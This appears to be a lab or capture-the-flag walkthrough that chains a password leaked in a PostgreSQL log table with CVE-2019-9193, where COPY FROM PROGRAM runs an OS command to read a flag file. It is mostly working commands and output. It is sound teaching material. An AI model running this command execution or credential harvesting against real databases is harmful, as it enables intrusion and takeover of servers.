# Vulnerability 1: Advanced Kill Chain (Information Leak to PostgreSQL RCE - CVE-2019-9193)

## Objective
Demonstrate a realistic attack path where a low-privileged user exploits an Information Disclosure vulnerability to escalate privileges and achieve Remote Code Execution (RCE) on the underlying operating system using CVE-2019-9193.

## Step-by-Step Manual Exploitation

### Step 1: Initial Access & Reconnaissance
As an attacker, we assume initial access to the database using compromised low-privilege credentials (`app_guest`). We connect to the `erp_prod` database to map out the attack surface.

```bash
docker exec -it dbsec_vuln1_cve psql -U app_guest -d erp_prod -W
# Password: guest123
```

Once inside, we enumerate the tables accessible to our user:

```sql
erp_prod=> \dt
```
**Output:**
```text
           List of relations
 Schema |    Name     | Type  |  Owner
--------+-------------+-------+----------
 public | employees   | table | postgres
 public | server_logs | table | postgres
(2 rows)
```

### Step 2: Information Disclosure (Data Dumping)
We notice an interesting table named `server_logs`. System logs often inadvertently contain sensitive information. We dump the entire contents of this table to inspect it for misconfigurations or hardcoded secrets.

```sql
erp_prod=> SELECT * FROM server_logs;
```
**Output:**
```text
 log_id |         event_time         | severity |                                        message
--------+----------------------------+----------+----------------------------------------------------------------------------------------
      1 | 2026-05-18 13:11:52.244706 | INFO     | Server started successfully.
      2 | 2026-05-18 13:11:52.244706 | WARNING  | Failed login attempt from 192.168.1.50
      3 | 2026-05-18 13:11:52.244706 | DEBUG    | Cronjob auth stored temporarily: db_backup_svc / B@ckup_Svc_99X! - TODO: Move to vault
      4 | 2026-05-18 13:11:52.244706 | INFO     | Weekly backup job completed.
(4 rows)
```
**Finding:** In row 3, the system administrators accidentally leaked the credentials for the backup service account (`db_backup_svc` / `B@ckup_Svc_99X!`) in plain text.

### Step 3: Privilege Escalation
We exit the low-privileged `app_guest` session and reconnect using the newly discovered credentials. 

```sql
erp_prod=> \q
```
```bash
docker exec -it dbsec_vuln1_cve psql -U db_backup_svc -d erp_prod -W
# Password: B@ckup_Svc_99X!
```

### Step 4: Remote Code Execution (CVE-2019-9193) & Flag Extraction
The `db_backup_svc` account likely has higher privileges, specifically the `pg_execute_server_program` role necessary for backups. This misconfiguration allows us to exploit CVE-2019-9193. 

We abuse the `COPY FROM PROGRAM` feature to execute system-level commands (Bash) from within the PostgreSQL context, extracting the hidden flag from the OS directory (`/tmp/flag.txt`).

**1. Create a temporary table to store the command output:**
```sql
erp_prod=> CREATE TABLE manual_exec(output text);
```

**2. Execute the OS command to read the flag and copy the result into our table:**
```sql
erp_prod=> COPY manual_exec FROM PROGRAM 'cat /tmp/flag.txt';
```

**3. Retrieve the final flag:**
```sql
erp_prod=> SELECT * FROM manual_exec;
```

**Final Output:**
```text
                  output
-------------------------------------------
 FLAG{CVE_2019_9193_Chained_With_Log_Leak}
(1 row)
```

**Conclusion:** We successfully achieved OS-level RCE by chaining an Information Disclosure vulnerability with a Privilege Misconfiguration (CVE-2019-9193).